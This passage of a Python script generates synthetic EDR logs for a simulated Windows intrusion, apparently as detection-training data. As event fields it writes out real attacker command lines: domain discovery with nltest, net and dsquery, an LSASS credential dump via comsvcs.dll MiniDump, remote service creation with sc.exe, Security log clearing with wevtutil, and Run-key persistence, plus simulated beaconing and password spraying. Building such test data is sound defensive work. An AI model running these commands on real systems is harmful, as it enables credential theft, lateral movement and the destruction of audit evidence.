            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\nltest.exe",
            "CommandLine": "nltest.exe /domain_trusts",
            "SHA256HashData": fake_sha256("nltest.exe"),
        },
        {
            "_time": "2026-12-27T11:14:27.000Z",
            "event_simpleName": "ProcessRollup2",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ParentBaseFileName": "svc_check.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\net.exe",
            "CommandLine": 'net.exe group "Domain Admins" /domain',
            "SHA256HashData": fake_sha256("net.exe"),
        },
        {
            "_time": "2026-12-27T11:14:40.000Z",
            "event_simpleName": "ProcessRollup2",
            "ComputerName": "SRV-WEB-02",
            "UserName": "IIS APPPOOL\\Portal",
            "ParentBaseFileName": "svc_check.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\dsquery.exe",
            "CommandLine": "dsquery.exe computer /domain",
            "SHA256HashData": fake_sha256("dsquery.exe"),
        },
        # 6. Malicious LSASS Handle Open (non-EDR process!)
        {
            "_time": "2026-12-27T11:16:08.000Z",
            "event_simpleName": "LsassHandleOpen",
            "ComputerName": "SRV-WEB-02",
            "UserName": "svc_app",
            "SourceProcessName": "svc_check.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\lsass.exe",
            "CommandLine": "rundll32.exe comsvcs.dll, MiniDump 684 C:\\Windows\\Temp\\lsass_ref.dmp full",
        },
        # 7. Lateral Movement via sc.exe remote service to SRV-APP-04
        {
            "_time": "2026-12-27T11:18:30.000Z",
            "event_simpleName": "ProcessRollup2",
            "ComputerName": "SRV-WEB-02",
            "UserName": "svc_app",
            "ParentBaseFileName": "svc_check.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\sc.exe",
            "CommandLine": r'sc.exe \\SRV-APP-04 create IronSync binPath= "\\SRV-APP-04\ADMIN$\svc_check.exe"',
            "SHA256HashData": fake_sha256("sc.exe"),
        },
        # 8. Defense Evasion: wevtutil clearing Security log
        {
            "_time": "2026-12-27T11:22:11.000Z",
            "event_simpleName": "ProcessRollup2",
            "ComputerName": "SRV-APP-04",
            "UserName": "svc_app",
            "ParentBaseFileName": "services.exe",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\System32\wevtutil.exe",
            "CommandLine": "wevtutil.exe cl Security",
            "SHA256HashData": fake_sha256("wevtutil.exe"),
        },
        # 8b. Persistence via Registry Run Key on SRV-APP-04
        {
            "_time": "2026-12-27T11:20:05.000Z",
            "event_simpleName": "RegGenericValueUpdate",
            "ComputerName": "SRV-APP-04",
            "UserName": "svc_app",
            "RegObjectName": r"\REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
            "RegValueName": "IronVaultAgent",
            "RegStringValue": r"C:\Windows\Temp\svc_check.exe --daemon",
            "ImageFileName": r"\Device\HarddiskVolume3\Windows\Temp\svc_check.exe",
        },
    ]

    # 9. C2 Beaconing: 24 periodic hits from SRV-WEB-02 to 203.0.113.55:8443
    for k in range(24):
        attack.append({
            "_time": iso_z(dt.datetime(2026, 12, 27, 11, 13, 0, tzinfo=dt.timezone.utc) + dt.timedelta(seconds=k * 60 + RNG.randint(-3, 3))),
            "event_simpleName": "NetworkConnectIP4",
            "ComputerName": "SRV-WEB-02",
            "UserName": "svc_app",
            "ContextBaseFileName": "svc_check.exe",
            "RemoteAddressIP4": beacon_ip,
            "RemotePort": 8443,
            "DomainName": "",
        })

    # 10. Password Spray -> Success from 192.0.2.88 (10 failed users + 1 success: svc_app!)
    spray_users = [f"emp{i:02d}" for i in range(1, 11)]
    for idx, u in enumerate(spray_users):
        attack.append({
            "_time": iso_z(dt.datetime(2026, 12, 27, 11, 5, 0, tzinfo=dt.timezone.utc) + dt.timedelta(seconds=idx * 12)),
            "event_simpleName": "UserLogonFailed",
            "ComputerName": "SRV-WEB-02",
            "UserName": u,
            "RemoteAddressIP4": spray_ip,
            "Result": "failure",
        })
    attack.append({
        "_time": "2026-12-27T11:08:40.000Z",
        "event_simpleName": "UserLogon",
        "ComputerName": "SRV-WEB-02",
        "UserName": "svc_app",
        "RemoteAddressIP4": spray_ip,
        "Result": "success",
    })

    events.extend(attack)
    events.sort(key=lambda e: e["_time"])
    meta = {"beacon_ip": beacon_ip, "spray_ip": spray_ip, "drop_sha": drop_sha}
    return events, meta


def main() -> None:
    DATA_DIR.mkdir(parents=True, exist_ok=True)
    mde_events, mde_meta = build_mde_dataset()
    falcon_events, falcon_meta = build_falcon_dataset()

    (DATA_DIR / "mde_logs.json").write_text(
        json.dumps(mde_events, indent=None, ensure_ascii=False), encoding="utf-8"
    )
    (DATA_DIR / "falcon_logs.json").write_text(
        json.dumps(falcon_events, indent=None, ensure_ascii=False), encoding="utf-8"
    )
    print(f"Generated MDE dataset:    {len(mde_events)} events (meta={mde_meta})")
    print(f"Generated Falcon dataset: {len(falcon_events)} events (meta={falcon_meta})")


if __name__ == "__main__":
    main()
